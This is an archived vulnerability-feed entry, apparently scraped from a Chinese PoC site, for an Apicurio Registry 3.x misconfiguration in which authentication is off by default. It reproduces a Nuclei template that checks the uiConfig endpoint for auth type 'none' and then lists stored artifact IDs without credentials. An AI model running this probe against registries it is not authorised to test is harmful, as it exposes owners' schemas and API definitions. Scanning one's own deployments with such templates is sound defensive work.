---
title: 'apicurio-registry-unauth: Apicurio Registry - Unauthenticated Access'
cve: ''
severity: 中危
type: ''
vendor: apicurio
product: apicurio_registry
published: '2026-11-16'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/apicurio-registry-unauth.yaml
biupoc_url: https://poc.biu.life/ti/_vguQlOHdzmQBZdeBgLu9DMphzRbKKwznNy5cNbVDiN5Tjw18JAjQU1dAi6fopQcPDAye7SbVoS0LpQaU1eHwhBZLzEok5Kqk0PIKmh1
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/apicurio-registry-unauth.yaml
---

# apicurio-registry-unauth: Apicurio Registry - Unauthenticated Access

> 数据来源：[BiuPoC](https://poc.biu.life/ti/_vguQlOHdzmQBZdeBgLu9DMphzRbKKwznNy5cNbVDiN5Tjw18JAjQU1dAi6fopQcPDAye7SbVoS0LpQaU1eHwhBZLzEok5Kqk0PIKmh1) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：apicurio_registry
- **收录日期**：2026-11-16
- **PoC 状态**：Public

## 描述

Apicurio Registry 3.x ships with authentication disabled by default (quarkus.oidc.tenant-enabled=false and no basic authentication configured). The always-public /apis/registry/v3/system/uiConfig endpoint then reports an auth type of none, and the core registry API is reachable without credentials. An unauthenticated attacker can enumerate and download every schema and API definition stored in the registry, and can create new artifacts and versions.

## PoC

```yaml
id: apicurio-registry-unauth

info:
  name: Apicurio Registry - Unauthenticated Access
  author: s4e-io
  severity: medium
  description: |
    Apicurio Registry 3.x ships with authentication disabled by default (quarkus.oidc.tenant-enabled=false and no basic authentication configured). The always-public /apis/registry/v3/system/uiConfig endpoint then reports an auth type of none, and the core registry API is reachable without credentials. An unauthenticated attacker can enumerate and download every schema and API definition stored in the registry, and can create new artifacts and versions.
  remediation: |
    Enable OIDC or basic authentication, enable role-based authorization, and restrict network access to the registry.
  reference:
    - https://www.apicur.io/registry/docs/apicurio-registry/3.0.x/getting-started/assembly-configuring-registry-security.html
    - https://github.com/Apicurio/apicurio-registry/blob/3.3.4/app/src/main/resources/application.properties
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:L/A:N
    cvss-score: 6.5
    cwe-id: CWE-306
  metadata:
    verified: true
    vendor: apicurio
    product: apicurio_registry
  tags: apicurio,apicurio-registry,exposure,misconfig,unauth

flow: http(1) && http(2)

http:
  - method: GET
    path:
      - "{{BaseURL}}/apis/registry/v3/system/uiConfig"

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains(content_type, "application/json")'
          - 'contains_all(body, "\"rbacEnabled\"", "\"obacEnabled\"")'
          - 'regex("\"auth\"\\s*:\\s*\\{[^}]*\"type\"\\s*:\\s*\"none\"", body)'
        condition: and
        internal: true

  - method: GET
    path:
      - "{{BaseURL}}/apis/registry/v3/search/artifacts"

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains(content_type, "application/json")'
          - 'contains_all(body, "\"artifacts\"", "\"count\"")'
        condition: and

    extractors:
      - type: json
        part: body
        json:
          - '.artifacts[].artifactId'
# digest: 4b0a00483046022100ab06635cbb3ca820b58288309f493d3d9e4ec1b114599d0214f5e57bc3f66920022100af04dce0ad29d7a05987ea3fa8bfd251c28dc0a0ded8763f855b58542ebdb95d:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_apicurio-registry-unauth-apicurio-registry-unauthenticated-access.yaml`](../../pocs/2026/2026_apicurio-registry-unauth-apicurio-registry-unauthenticated-access.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/apicurio-registry-unauth.yaml
